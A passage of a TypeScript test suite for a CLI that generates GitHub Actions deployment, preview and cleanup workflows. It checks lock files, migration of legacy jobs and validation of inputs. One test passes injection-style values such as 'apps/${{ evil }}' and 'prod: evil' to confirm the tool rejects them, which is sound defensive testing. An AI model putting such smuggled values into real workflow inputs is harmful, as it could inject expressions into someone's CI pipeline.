            generatedIds: target.generatedIds.filter(
              (id) => id !== "tailor-deploy/tailor-slack-prereq",
            ),
          },
        ],
      });

      await expect(setupTarget(opts)).rejects.toThrow(/--force/);
      await setupTarget({ ...opts, force: true });

      expect(fs.readFileSync(wfPath(), "utf-8")).toBe(edited);
    });

    test.each([false, true])(
      "stops on a user tailor- step in a legacy entry, naming it (force: %s)",
      async (force) => {
        const opts = baseOptions({ workspaceName: "my-app" });
        await setupTarget(opts);
        const generated = fs.readFileSync(wfPath(), "utf-8");
        const edited = generated.replace(
          "      - id: tailor-apply\n",
          "      - id: tailor-build-frontend\n        run: echo build\n      - id: tailor-apply\n",
        );
        fs.writeFileSync(wfPath(), edited);
        const lock = readLock(testDir);
        const [target] = lock?.targets ?? [];
        if (!lock || !target) throw new Error("expected a lock target");
        writeLock(testDir, {
          ...lock,
          targets: [{ ...target, contentHash: hashContent(generated) }],
        });

        await expect(setupTarget({ ...opts, force })).rejects.toThrow(
          /"tailor-deploy\/tailor-build-frontend" uses the tailor- prefix/,
        );

        expect(fs.readFileSync(wfPath(), "utf-8")).toBe(edited);
      },
    );

    test("runs the jobs it adds on the runner every managed job was moved to", async () => {
      const opts = baseOptions({ workspaceName: "my-app" });
      await setupTarget(opts);
      const edited = fs
        .readFileSync(wfPath(), "utf-8")
        .replaceAll("runs-on: ubuntu-latest", "runs-on: [self-hosted, linux]");
      fs.writeFileSync(wfPath(), edited);
      const erdOpts = { ...opts, erdPreview: true, loadErdNamespaces: async () => ["tailordb"] };

      await setupTarget(erdOpts);

      const content = fs.readFileSync(wfPath(), "utf-8");
      expect(content).toContain("  tailor-erd-preview:\n");
      expect(content).not.toContain("ubuntu-latest");
      const [target] = readLock(testDir)?.targets ?? [];
      expect(target?.contentHash).toBe(computeManagedHash(content, target?.generatedIds ?? []));
      await setupTarget(erdOpts);
      expect(fs.readFileSync(wfPath(), "utf-8")).toBe(content);
    });

    test("replaces an invalid YAML file of a legacy entry on --force", async () => {
      const opts = baseOptions({ workspaceName: "my-app" });
      await setupTarget(opts);
      const generated = fs.readFileSync(wfPath(), "utf-8");
      fs.appendFileSync(wfPath(), "jobs: [\n");
      const lock = readLock(testDir);
      const [target] = lock?.targets ?? [];
      if (!lock || !target) throw new Error("expected a lock target");
      writeLock(testDir, {
        ...lock,
        targets: [{ ...target, contentHash: hashContent(generated) }],
      });

      await expect(setupTarget(opts)).rejects.toThrow(/not valid YAML/);
      await setupTarget({ ...opts, force: true });

      expect(fs.readFileSync(wfPath(), "utf-8")).toBe(generated);
    });
  });

  test("records and renders --restrict-dispatch", async () => {
    await setupTarget(baseOptions({ workspaceName: "my-app", restrictDispatch: true }));
    const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8");
    expect(wf).toContain("github.ref == 'refs/heads/main'");
    expect(readLock(testDir)?.targets[0]).toMatchObject({ inputs: { restrictDispatch: true } });
  });

  describe("--ghes", () => {
    const wfPath = () => path.join(testDir, ".github/workflows/tailor-my-app.yml");
    const erdOptions = (ghes: boolean) =>
      baseOptions({
        workspaceName: "my-app",
        erdPreview: true,
        ghes,
        loadErdNamespaces: async () => ["tailordb"],
      });

    test("records the choice and uploads ERD viewers with upload-artifact v3", async () => {
      await setupTarget(erdOptions(true));

      expect(fs.readFileSync(wfPath(), "utf-8")).toContain(UPLOAD_ARTIFACT_V3);
      expect(readLock(testDir)?.targets[0]?.inputs).toMatchObject({ erdPreview: true, ghes: true });
    });

    test("is not recorded when off", async () => {
      await setupTarget(erdOptions(false));

      expect(fs.readFileSync(wfPath(), "utf-8")).toContain(UPLOAD_ARTIFACT_GITHUB_COM);
      expect(readLock(testDir)?.targets[0]?.inputs).not.toHaveProperty("ghes");
    });

    test("is rejected without --erd-preview, before anything is written", async () => {
      await expect(
        setupTarget(baseOptions({ workspaceName: "my-app", ghes: true })),
      ).rejects.toThrow(/--ghes .*--erd-preview/);

      expect(fs.existsSync(wfPath())).toBe(false);
      expect(readLock(testDir)).toBeNull();
    });

    test("switches an existing workflow to and from GitHub Enterprise Server without --force", async () => {
      await setupTarget(erdOptions(false));
      await setupTarget(erdOptions(true));
      expect(fs.readFileSync(wfPath(), "utf-8")).toContain(UPLOAD_ARTIFACT_V3);
      expect(fs.readFileSync(wfPath(), "utf-8")).not.toContain(UPLOAD_ARTIFACT_GITHUB_COM);

      await setupTarget(erdOptions(false));
      expect(fs.readFileSync(wfPath(), "utf-8")).toContain(UPLOAD_ARTIFACT_GITHUB_COM);
      expect(fs.readFileSync(wfPath(), "utf-8")).not.toContain(UPLOAD_ARTIFACT_V3);
      expect(readLock(testDir)?.targets[0]?.inputs).not.toHaveProperty("ghes");
    });
  });

  describe("--pr-artifacts", () => {
    const options = (overrides: Partial<BranchSetupOptions>) =>
      baseOptions({
        workspaceName: "my-app",
        erdPreview: true,
        loadErdNamespaces: async () => ["tailordb"],
        ...overrides,
      });

    test.each([
      {
        target: "branch with --erd-preview",
        setup: () => options({ prArtifacts: true }),
        file: ".github/workflows/tailor-my-app.yml",
        job: "tailor-plan",
        step: "tailor-plan",
        inputs: { "pr-artifact": "true", sticky: "true" },
        erdComment: true,
      },
      {
        target: "branch without --erd-preview",
        setup: () => options({ prArtifacts: true, erdPreview: false }),
        file: ".github/workflows/tailor-my-app.yml",
        job: "tailor-plan",
        step: "tailor-plan",
        inputs: { "pr-artifact": "true", sticky: "true" },
        erdComment: false,
      },
      {
        target: "preview",
        setup: () => previewOptions({ workspaceName: "my-app", prArtifacts: true }),
        file: ".github/workflows/tailor-my-app-preview.yml",
        job: "tailor-preview-deploy",
        step: "tailor-preview-comment",
        inputs: {
          "pr-artifact": "true",
          sticky: "true",
          "deploy-result": "${{ steps.tailor-preview-deploy.outputs.result }}",
        },
        erdComment: false,
      },
    ])(
      "$target: records the choice and publishes from the comment step",
      async ({ setup, file, job, step, inputs, erdComment }) => {
        await setupTarget(setup());

        const content = fs.readFileSync(path.join(testDir, file), "utf-8");
        const workflow = parseYAML(content) as GeneratedWorkflow;
        expect(
          workflow.jobs[job]?.steps.find((candidate) => candidate.id === step)?.with,
        ).toMatchObject(inputs);
        expect(content.includes("id: tailor-download-erd-viewers")).toBe(erdComment);
        expect(readLock(testDir)?.targets[0]?.inputs).toMatchObject({ prArtifacts: true });
      },
    );

    test.each([
      { prArtifacts: true, sticky: "true" },
      { prArtifacts: false, sticky: undefined },
    ])(
      "preview with prArtifacts $prArtifacts: closing the pull request sets sticky to $sticky",
      async ({ prArtifacts, sticky }) => {
        await setupTarget(previewOptions({ workspaceName: "my-app", prArtifacts }));

        const workflow = parseYAML(
          fs.readFileSync(
            path.join(testDir, ".github/workflows/tailor-my-app-preview-cleanup.yml"),
            "utf-8",
          ),
        ) as GeneratedWorkflow;
        const inputs = workflow.jobs["tailor-preview-cleanup"]?.steps.find(
          ({ id }) => id === "tailor-preview-cleanup",
        )?.with as Record<string, unknown>;
        expect(inputs["prune-expired"]).toBe("true");
        expect(inputs.sticky).toBe(sticky);
      },
    );

    test("is rejected with --ghes, even without --erd-preview, before anything is written", async () => {
      await expect(
        setupTarget(options({ prArtifacts: true, ghes: true, erdPreview: false })),
      ).rejects.toThrow(/--pr-artifacts .*--ghes/);

      expect(fs.existsSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"))).toBe(false);
      expect(readLock(testDir)).toBeNull();
    });
  });

  describe("--architecture-preview", () => {
    test("records the choice and publishes the architecture viewer", async () => {
      await setupTarget(baseOptions({ workspaceName: "my-app", architecturePreview: true }));

      expect(
        fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8"),
      ).toContain("id: tailor-publish-architecture-preview");
      expect(readLock(testDir)?.targets[0]?.inputs).toMatchObject({ architecturePreview: true });
    });

    test("is rejected with --ghes, even without --erd-preview, before anything is written", async () => {
      await expect(
        setupTarget(
          baseOptions({ workspaceName: "my-app", architecturePreview: true, ghes: true }),
        ),
      ).rejects.toThrow(
        "--architecture-preview cannot be used with --ghes: pull request artifacts are available on GitHub.com only.",
      );

      expect(fs.existsSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"))).toBe(false);
      expect(readLock(testDir)).toBeNull();
    });
  });

  test("errors on an unmanaged pre-existing file", async () => {
    const wf = path.join(testDir, ".github/workflows/tailor-my-app.yml");
    fs.mkdirSync(path.dirname(wf), { recursive: true });
    fs.writeFileSync(wf, "name: hand written\n");
    await expect(setupTarget(baseOptions({ workspaceName: "my-app" }))).rejects.toThrow(
      /unmanaged|--force/,
    );
  });

  test("restores a deleted file from the lock", async () => {
    const opts = baseOptions({ workspaceName: "my-app" });
    await setupTarget(opts);
    const wf = path.join(testDir, ".github/workflows/tailor-my-app.yml");
    fs.rmSync(wf);
    await setupTarget(opts);
    expect(fs.existsSync(wf)).toBe(true);
  });

  test("rejects an invalid workspace name", async () => {
    await expect(setupTarget(baseOptions({ workspaceName: "Bad_Name" }))).rejects.toThrow(
      /Invalid workspace name/,
    );
  });

  describe("preview name length", () => {
    test("accepts a 50-character preview name", async () => {
      const name = "a".repeat(50);
      await setupTarget(previewOptions({ workspaceName: name }));
      expect(readLock(testDir)?.targets[0]).toMatchObject({ kind: "preview", workspaceName: name });
    });

    test.each([
      ["--name", { workspaceName: "a".repeat(51) }],
      ["the config name", { loadConfigName: async () => "a".repeat(51) }],
    ] as const)(
      "rejects a 51-character preview name from %s before writing anything",
      async (_label, overrides) => {
        await expect(setupTarget(previewOptions(overrides))).rejects.toThrow(
          /at most 50 characters[\s\S]*-pr-<number>/,
        );
        expect(fs.existsSync(path.join(testDir, ".github"))).toBe(false);
      },
    );

    test("branch and tag targets still accept a 63-character name", async () => {
      const name = "a".repeat(63);
      await setupTarget(baseOptions({ workspaceName: name }));
      await setupTarget({ ...baseOptions({ workspaceName: name }), kind: "tag", tagPattern: "v*" });
      expect(readLock(testDir)?.targets.map((t) => [t.kind, t.workspaceName])).toEqual([
        ["branch", name],
        ["tag", name],
      ]);
    });
  });

  test.each([
    ["branch name", { branch: "feat,bar" }, /Invalid branch name/],
    ["environment name", { environment: "prod: evil" }, /Invalid environment name/],
    ["--dir", { dir: "apps/${{ evil }}" }, /Invalid --dir/],
  ] as const)("rejects a %s with YAML-unsafe characters", async (_label, overrides, error) => {
    await expect(
      setupTarget(baseOptions({ workspaceName: "my-app", ...overrides })),
    ).rejects.toThrow(error);
  });

  test("rejects a tag pattern with YAML-unsafe characters", async () => {
    await expect(
      setupTarget({
        kind: "tag",
        workspaceName: "my-app",
        tagPattern: "v* #${{ evil }}",
        dir: ".",
        force: false,
        outputDir: testDir,
        gitRunner: () => "origin/main",
        loadConfigName: async () => "cfg-app",
        loadConfigId: async () => undefined,
      }),
    ).rejects.toThrow(/Invalid tag pattern/);
  });

  test("normalizes a --dir with ./ prefix and trailing slash", async () => {
    fs.mkdirSync(path.join(testDir, "apps/backend"), { recursive: true });
    fs.writeFileSync(
      path.join(testDir, "apps/backend/tailor.config.ts"),
      `import { defineConfig } from "@tailor-platform/sdk";\nexport default defineConfig({ name: "my-app" });\n`,
      "utf-8",
    );
    const opts = baseOptions({
      workspaceName: "my-app",
      dir: "./apps/backend/",
      loadConfigName: async () => "my-app",
      loadConfigId: async () => undefined,
    });
    await setupTarget(opts);
    const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8");
    expect(wf).toContain("path-patterns: |\n            apps/backend/**\n");
    expect(wf).not.toContain("apps/backend//");
    expect(wf).not.toContain('["./apps');
  });

  test("errors when the config is missing", async () => {
    fs.rmSync(path.join(testDir, "tailor.config.ts"));
    await expect(setupTarget(baseOptions({ workspaceName: "my-app" }))).rejects.toThrow(
      /tailor\.config\.ts not found/,
    );
  });

  test("branch and tag targets coexist under the same workspace name", async () => {
    // Branch target generates tailor-my-app.yml; tag target generates
    // tailor-my-app-tag.yml — no filename collision, no --name workaround needed.
    await setupTarget(baseOptions({ workspaceName: "my-app" }));
    await expect(
      setupTarget({
        kind: "tag",
        workspaceName: "my-app",
        tagPattern: "v*",
        dir: ".",
        force: false,
        outputDir: testDir,
        gitRunner: () => "origin/main",
        loadConfigName: async () => "cfg-app",
        loadConfigId: async () => undefined,
      }),
    ).resolves.toMatchObject({ file: ".github/workflows/tailor-my-app-tag.yml" });
    const lock = readLock(testDir);
    expect(lock?.targets).toHaveLength(2);
    expect(lock?.targets.map((t) => t.file).toSorted()).toEqual([
      ".github/workflows/tailor-my-app-tag.yml",
      ".github/workflows/tailor-my-app.yml",
    ]);
  });

  test("next steps point to `tailor setup ci env` for the environment's secrets and variables", async () => {
    using log = vi.spyOn(logger, "log").mockImplementation(() => {});
    printTargetNextSteps(
      await setupTarget(baseOptions({ workspaceName: "my-app", environment: "stg" })),
    );
    const output = log.mock.calls.map(([line]) => line).join("\n");

    expect(output).toContain("tailor setup ci env --environment stg");
    expect(output).not.toContain("gh secret set");
  });

  test("next steps name the plan environment too when the plan environment is split", async () => {
    using log = vi.spyOn(logger, "log").mockImplementation(() => {});
    printTargetNextSteps(
      await setupTarget(
        baseOptions({ workspaceName: "my-app", environment: "stg", splitPlanEnvironment: true }),
      ),
    );
    const output = log.mock.calls.map(([line]) => line).join("\n");

    expect(output).toContain('the "stg" and "stg-plan" environments need');
    expect(output).toMatch(/tailor setup ci env --environment stg --environment stg-plan +#/);
    expect(output).toMatch(
      /tailor setup ci env --environment stg --environment stg-plan --check +#/,
    );
  });

  test.each([
    {
      splitPlanEnvironment: false,
      heading: 'the "stg" and "migration-test" environments need',
      flags: "--environment stg --environment migration-test",
    },
    {
      splitPlanEnvironment: true,
      heading: 'the "stg" and "stg-plan" and "migration-test" environments need',
      flags: "--environment stg --environment stg-plan --environment migration-test",
    },
  ])(
    "next steps name the dedicated migration test environment (splitPlanEnvironment=$splitPlanEnvironment)",
    async ({ splitPlanEnvironment, heading, flags }) => {
      using log = vi.spyOn(logger, "log").mockImplementation(() => {});
      printTargetNextSteps(
        await setupTarget(
          baseOptions({
            workspaceName: "my-app",
            environment: "stg",
            migrationTest: true,
            migrationTestEnvironment: "migration-test",
            loadHasMigrations: async () => true,
            splitPlanEnvironment,
          }),
        ),
      );
      const output = log.mock.calls.map(([line]) => line).join("\n");

      expect(output).toContain(heading);
      expect(output).toMatch(new RegExp(`tailor setup ci env ${flags} +# gh commands`));
      expect(output).toContain(`tailor setup ci env ${flags} --format terraform`);
      expect(output).toContain(`tailor setup ci env ${flags} --check`);
    },
  );

  test.each(["stg", "STG", "stg-plan", "STG-PLAN"])(
    "next steps list a shared migration test environment only once (%s)",
    async (migrationTestEnvironment) => {
      using log = vi.spyOn(logger, "log").mockImplementation(() => {});
      printTargetNextSteps(
        await setupTarget(
          baseOptions({
            workspaceName: "my-app",
            environment: "stg",
            migrationTest: true,
            migrationTestEnvironment,
            loadHasMigrations: async () => true,
            splitPlanEnvironment: true,
          }),
        ),
      );
      const output = log.mock.calls.map(([line]) => line).join("\n");

      expect(output).toContain('the "stg" and "stg-plan" environments need');
      expect(output).toMatch(/tailor setup ci env --environment stg --environment stg-plan +#/);
      expect(output).toContain(
        "tailor setup ci env --environment stg --environment stg-plan --format terraform",
      );
      expect(output).toContain(
        "tailor setup ci env --environment stg --environment stg-plan --check",
      );
    },
  );

  test("next steps suggest checking with --check what the environment still lacks", async () => {
    using log = vi.spyOn(logger, "log").mockImplementation(() => {});
    printTargetNextSteps(
      await setupTarget(baseOptions({ workspaceName: "my-app", environment: "stg" })),
    );
    const output = log.mock.calls.map(([line]) => line).join("\n");

    expect(output).toMatch(/tailor setup ci env --environment stg --check +# .*still missing/);
  });

  test("next steps leave where each value comes from to `tailor setup ci env`", async () => {
    using log = vi.spyOn(logger, "log").mockImplementation(() => {});
    printTargetNextSteps(
      await setupTarget(baseOptions({ workspaceName: "my-app", environment: "stg" })),
    );
    const output = log.mock.calls.map(([line]) => line).join("\n");

    expect(output).toContain("where each value comes from");
    expect(output).not.toContain("tailor workspace create");
  });

  test("preview next steps do not ask for a workspace id", async () => {
    using log = vi.spyOn(logger, "log").mockImplementation(() => {});
    printTargetNextSteps(
      await setupTarget({
        kind: "preview",
        workspaceName: "my-app",
        region: "us-west",
        dir: ".",
        force: false,
        outputDir: testDir,
        gitRunner: () => "origin/main",
        loadConfigName: async () => "my-app",
        loadConfigId: async () => undefined,
      }),
    );
    const output = log.mock.calls.map(([line]) => line).join("\n");

    expect(output).toContain("tailor setup ci env");
    expect(output).not.toContain("TAILOR_PLATFORM_WORKSPACE_ID");
    expect(output).not.toContain("tailor workspace create");
  });

  test("preview: generates a -preview.yml workflow and records kind in lock", async () => {
    await setupTarget({
      kind: "preview",
      workspaceName: "my-app",
      region: "us-west",
      dir: ".",
      force: false,
      outputDir: testDir,
      gitRunner: () => "origin/main",
      loadConfigName: async () => "my-app",
      loadConfigId: async () => undefined,
    });
    const wf = path.join(testDir, ".github/workflows/tailor-my-app-preview.yml");
    expect(fs.existsSync(wf)).toBe(true);
    const content = fs.readFileSync(wf, "utf-8");
    expect(() => parseYAML(content)).not.toThrow();
    expect(content).not.toMatch(NO_MARKER);
    expect(content).toContain("id: tailor-drift-check");
    const lock = readLock(testDir);
    expect(lock?.targets[0]).toMatchObject({ kind: "preview", workspaceName: "my-app" });
    expect(lock?.targets[0]?.generatedIds).toContain("tailor-preview-deploy/tailor-drift-check");
  });

  describe("preview: cleanup workflow", () => {
    const opts = () => previewOptions({ workspaceName: "my-app" });
    const cleanupFile = ".github/workflows/tailor-my-app-preview-cleanup.yml";
    const previewFile = ".github/workflows/tailor-my-app-preview.yml";
    const read = (file: string) => fs.readFileSync(path.join(testDir, file), "utf-8");

    test("generates it beside the preview workflow and records it in the preview target", async () => {
      await setupTarget(opts());

      const content = read(cleanupFile);
      const [target] = readLock(testDir)?.targets ?? [];
      expect(parseYAML(content)).toMatchObject({
        on: { pull_request_target: { types: ["closed"] } },
      });
      expect(target?.cleanup).toMatchObject({
        file: cleanupFile,
        templateVersion: TEMPLATE_VERSION,
        generatedIds: expect.arrayContaining(["tailor-preview-cleanup/tailor-preview-cleanup"]),
      });
      expect(target?.cleanup?.contentHash).toBe(
        computeManagedHash(content, target?.cleanup?.generatedIds ?? []),
      );
    });

    test("refuses a branch target whose workflow file is that cleanup workflow, even with --force", async () => {
      await setupTarget(opts());
      const before = read(cleanupFile);

      await expect(
        setupTarget(baseOptions({ workspaceName: "my-app-preview-cleanup", force: true })),
      ).rejects.toThrow(`A preview target already owns ${cleanupFile}`);
      expect(read(cleanupFile)).toBe(before);
      expect(readLock(testDir)?.targets).toHaveLength(1);
    });

    test("refuses a preview target whose cleanup workflow is a branch target's file, even with --force", async () => {
      await setupTarget(baseOptions({ workspaceName: "my-app-preview-cleanup" }));
      const before = read(cleanupFile);

      await expect(setupTarget({ ...opts(), force: true })).rejects.toThrow(
        `A branch target already owns ${cleanupFile}`,
      );
      expect(read(cleanupFile)).toBe(before);
      expect(fs.existsSync(path.join(testDir, previewFile))).toBe(false);
    });

    describe("on a preview workflow generated before the cleanup moved out of it", () => {
      const legacyCleanupJob = [
        "  tailor-preview-cleanup:",
        "    if: |-",
        "      github.event.action == 'closed' &&",
        "      !github.event.pull_request.head.repo.fork",
        "    runs-on: [self-hosted, linux]",
        "    timeout-minutes: 15",
        "    environment: my-app",
        "    permissions:",
        "      contents: read",
        "      pull-requests: write",
        "    steps:",
        "      - id: tailor-checkout",
        "        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1",
        "        with:",
        "          persist-credentials: false",
        "      - name: Authenticate to the private registry",
        "        run: echo authenticated",
        "      - id: tailor-setup",
        `        uses: tailor-platform/actions/setup@${ACTIONS_SHA} # ${ACTIONS_VERSION}`,
        "        with:",
        "          package-manager: pnpm",
        "      - id: tailor-install",
        `        uses: tailor-platform/actions/install@${ACTIONS_SHA} # ${ACTIONS_VERSION}`,
        "        with:",
        "          package-manager: pnpm",
        "          install-command: pnpm install --frozen-lockfile",
        "      - id: tailor-preview-cleanup",
        `        uses: tailor-platform/actions/preview-cleanup@${ACTIONS_SHA} # ${ACTIONS_VERSION}`,
        "        with:",
        "          workspace-name-prefix: my-app",
        '          prune-expired: "true"',
        "          organization-id: ${{ vars.TAILOR_PLATFORM_ORGANIZATION_ID }}",
        "          folder-id: ${{ vars.TAILOR_PLATFORM_FOLDER_ID }}",
        "          package-manager: pnpm",
        "          platform-client-id: ${{ vars.TAILOR_PLATFORM_MACHINE_USER_CLIENT_ID || secrets.TAILOR_PLATFORM_MACHINE_USER_CLIENT_ID }}",
        "          platform-client-secret: ${{ secrets.TAILOR_PLATFORM_MACHINE_USER_CLIENT_SECRET }}",
        "          github-token: ${{ secrets.GITHUB_TOKEN }}",
        "",
        "",
      ].join("\n");
      const legacyCleanupIds = [
        "tailor-preview-cleanup",
        "tailor-preview-cleanup/tailor-checkout",
        "tailor-preview-cleanup/tailor-setup",
        "tailor-preview-cleanup/tailor-install",
        "tailor-preview-cleanup/tailor-preview-cleanup",
      ];
      const userEnv = "env:\n  NPM_CONFIG_REGISTRY: https://npm.example.com\n\n";

      async function writeLegacy(
        legacyJobs: { cleanupJob?: string; userJob?: string } = {},
      ): Promise<{ generated: string; legacy: string }> {
        const { cleanupJob = legacyCleanupJob, userJob = "" } = legacyJobs;
        await setupTarget(opts());
        const generated = read(previewFile);
        const resultNeeds = "    needs:\n      - tailor-preview-deploy\n";
        expect(generated).toContain(resultNeeds);
        const legacy = generated
          .replace(/^jobs:\n/m, `${userEnv}jobs:\n`)
          .replace(
            "  tailor-preview-result:\n",
            `${cleanupJob}${userJob}  tailor-preview-result:\n`,
          )
          .replace(resultNeeds, `${resultNeeds}      - tailor-preview-cleanup\n`);
        fs.writeFileSync(path.join(testDir, previewFile), legacy);
        fs.rmSync(path.join(testDir, cleanupFile));
        const lock = readLock(testDir);
        const [target] = lock?.targets ?? [];
        if (!lock || !target) throw new Error("expected a lock target");
        const generatedIds = [...target.generatedIds, ...legacyCleanupIds];
        writeLock(testDir, {
          ...lock,
          targets: [
            {
              kind: target.kind,
              workspaceName: target.workspaceName,
              file: target.file,
              templateVersion: TEMPLATE_VERSION - 1,
              inputs: target.inputs,
              generatedIds,
              contentHash: computeManagedHash(legacy, generatedIds),
            },
          ],
        });
        return { generated, legacy };
      }

      test("moves the cleanup job with your steps and settings into the cleanup workflow", async () => {
        const { generated } = await writeLegacy();

        await setupTarget(opts());

        expect(read(previewFile)).toBe(generated.replace(/^jobs:\n/m, `${userEnv}jobs:\n`));
        const cleanup = parseYAML(read(cleanupFile)) as {
          env?: unknown;
          jobs: Record<
            string,
            {
              if?: string;
              "runs-on"?: unknown;
              steps: { id?: string; name?: string; with?: unknown }[];
            }
          >;
        };
        const job = cleanup.jobs["tailor-preview-cleanup"];
        expect(cleanup.env).toEqual({ NPM_CONFIG_REGISTRY: "https://npm.example.com" });
        expect(job?.["runs-on"]).toEqual(["self-hosted", "linux"]);
        expect(job?.if).toBe(
          "${{ github.event.pull_request.head.repo.full_name == github.repository }}",
        );
        expect(job?.steps.map((step) => step.id ?? step.name)).toEqual([
          "tailor-checkout",
          "Authenticate to the private registry",
          "tailor-setup",
          "tailor-install",
          "tailor-env-check",
          "tailor-preview-cleanup",
        ]);
        expect(job?.steps.find((step) => step.id === "tailor-install")?.with).toMatchObject({
          "install-command": "pnpm install --frozen-lockfile",
        });
        const recorded = readLock(testDir)?.targets[0]?.cleanup;
        expect(recorded?.contentHash).toBe(
          computeManagedHash(read(cleanupFile), recorded?.generatedIds ?? []),
        );
      });

      test.each([
        [
          "an earlier template's",
          "tailor-preview-my-app-${{ (github.event.action == 'closed' || github.event.pull_request.state == 'open') && github.event.pull_request.number || github.run_id }}",
        ],
        [
          "the last template's",
          "tailor-preview-my-app-${{ (github.event.action == 'closed' || github.event.pull_request.state == 'open') && format('pr-{0}', github.event.pull_request.number) || format('run-{0}', github.run_id) }}",
        ],
        ["your", "my-custom-${{ github.event.pull_request.number }}"],
      ])(
        "copies %s concurrency group of the preview workflow into the cleanup workflow",
        async (_name, group) => {
          const { legacy } = await writeLegacy();
          const concurrency = /^concurrency:\n(?: {2}.*\n)+/m;
          expect(legacy).toMatch(concurrency);
          fs.writeFileSync(
            path.join(testDir, previewFile),
            legacy.replace(
              concurrency,
              `concurrency:\n  group: ${group}\n  cancel-in-progress: true\n`,
            ),
          );

          await setupTarget(opts());

          const groupOf = (file: string) =>
            String(
              (parseYAML(read(file)) as { concurrency?: { group?: unknown } }).concurrency?.group,
            );
          const pullRequest = { number: 42 };
          expect(groupOf(previewFile)).toBe(group);
          expect(groupOf(cleanupFile)).toBe(group);
          expect(
            expandExpressions(groupOf(cleanupFile), {
              run_id: 9002,
              event: { action: "closed", pull_request: { ...pullRequest, state: "closed" } },
            }),
          ).toBe(
            expandExpressions(groupOf(previewFile), {
              run_id: 9001,
              event: { action: "synchronize", pull_request: { ...pullRequest, state: "open" } },
            }),
          );
        },
      );

      test("warns about a job of yours that checks for a closed pull request", async () => {
        await writeLegacy({
          userJob:
            "  notify-closed:\n" +
            "    if: github.event.action == 'closed' && github.event.pull_request.merged\n" +
            "    runs-on: ubuntu-latest\n" +
            "    steps:\n" +
            "      - run: echo merged\n\n" +
            "  archive:\n" +
            "    if: ${{ 'closed' == github.event.action }}\n" +
            "    runs-on: ubuntu-latest\n" +
            "    steps:\n" +
            "      - run: echo archived\n\n" +
            "  e2e:\n" +
            "    if: github.event.action != 'closed'\n" +
            "    runs-on: ubuntu-latest\n" +
            "    steps:\n" +
            "      - run: echo e2e\n\n",
        });
        using warn = vi.spyOn(logger, "warn").mockImplementation(() => {});

        await setupTarget(opts());

        expect(warn.mock.calls).toEqual(
          ["notify-closed", "archive"].map((jobId) => [
            `${previewFile}: your job "${jobId}" checks for a closed pull request, which ` +
              `no longer starts this workflow. Move it into ${cleanupFile}.`,
          ]),
        );
        expect(parseYAML(read(previewFile))).toMatchObject({
          jobs: {
            "notify-closed": expect.anything(),
            archive: expect.anything(),
            e2e: expect.anything(),
          },
        });
      });

      test("stops without writing when a job of yours needs the cleanup job", async () => {
        const { legacy } = await writeLegacy({
          userJob:
            "  notify:\n    needs: tailor-preview-cleanup\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo done\n\n",
        });

        await expect(setupTarget(opts())).rejects.toThrow(
          /Job "notify" needs tailor-preview-cleanup, which the SDK no longer generates/,
        );
        expect(read(previewFile)).toBe(legacy);
        expect(fs.existsSync(path.join(testDir, cleanupFile))).toBe(false);
      });

      test("stops without writing on a cleanup workflow file it did not generate", async () => {
        const { legacy } = await writeLegacy();
        fs.writeFileSync(path.join(testDir, cleanupFile), "name: mine\n");

        await expect(setupTarget(opts())).rejects.toThrow(
          /tailor-my-app-preview-cleanup\.yml: An unmanaged workflow file already exists/,
        );
        expect(read(previewFile)).toBe(legacy);
        expect(read(cleanupFile)).toBe("name: mine\n");
      });

      test("stops without writing on a cleanup job that is not a mapping", async () => {
        const { legacy } = await writeLegacy({ cleanupJob: "  tailor-preview-cleanup: oops\n\n" });

        await expect(setupTarget(opts())).rejects.toThrow(
          /tailor-my-app-preview\.yml: The job "tailor-preview-cleanup" is not a mapping/,
        );
        expect(read(previewFile)).toBe(legacy);
        expect(fs.existsSync(path.join(testDir, cleanupFile))).toBe(false);
      });

      test("generates a fresh cleanup workflow when the preview workflow lost the cleanup job", async () => {
        await writeLegacy({ cleanupJob: "" });

        await setupTarget(opts());

        const [target] = readLock(testDir)?.targets ?? [];
        expect(target?.cleanup?.contentHash).toBe(
          computeManagedHash(
            renderPreviewCleanupWorkflow(previewBase).content,
            target?.cleanup?.generatedIds ?? [],
          ),
        );
        expect(target?.cleanup?.contentHash).toBe(
          computeManagedHash(read(cleanupFile), target?.cleanup?.generatedIds ?? []),
        );
      });
    });
  });

  test.each([false, true])(
    "preview: updating a released workflow adds URL maps and keeps user jobs (remove outputs: %s)",
    async (removeOutputs) => {
      const opts = {
        kind: "preview",
        workspaceName: "my-app",
        region: "us-west",
        dir: ".",
        force: false,
        outputDir: testDir,
        gitRunner: () => "origin/main",
        loadConfigName: async () => "my-app",
        loadConfigId: async () => undefined,
      } as const;
      await setupTarget(opts);
      const wf = path.join(testDir, ".github/workflows/tailor-my-app-preview.yml");
      const outputsBlock =
        "    outputs:\n" +
        "      workspace-id: ${{ steps.tailor-preview-deploy.outputs.workspace-id }}\n" +
        "      workspace-name: ${{ steps.tailor-preview-deploy.outputs.workspace-name }}\n" +
        "      app-url: ${{ steps.tailor-preview-deploy.outputs.app-url }}\n";
      const userJob =
        "  e2e:\n" +
        "    needs: tailor-preview-deploy\n" +
        "    runs-on: ubuntu-latest\n" +
        "    steps:\n" +
        "      - run: echo ${{ needs.tailor-preview-deploy.outputs.app-url }}\n";
      const released = fs.readFileSync(
        path.join(import.meta.dirname, "test-helpers/fixtures/preview-v0.18.0.yml.fixture"),
        "utf-8",
      );
      expect(released).toContain(outputsBlock);
      const legacy = (removeOutputs ? released.replace(outputsBlock, "") : released).concat(
        userJob,
      );
      fs.writeFileSync(wf, legacy);
      const lock = readLock(testDir);
      const [target] = lock?.targets ?? [];
      if (!lock || !target) throw new Error("expected a lock target");
      writeLock(testDir, {
        ...lock,
        targets: [
          {
            ...target,
            templateVersion: TEMPLATE_VERSION - 1,
            contentHash: computeManagedHash(legacy, target.generatedIds),
          },
        ],
      });

      await setupTarget(opts);

      const updated = parseYAML(fs.readFileSync(wf, "utf-8")) as {
        jobs: Record<string, { outputs?: Record<string, string> }>;
      };
      expect(updated.jobs["tailor-preview-deploy"]?.outputs).toEqual({
        "workspace-id": "${{ steps.tailor-preview-deploy.outputs.workspace-id }}",
        "workspace-name": "${{ steps.tailor-preview-deploy.outputs.workspace-name }}",
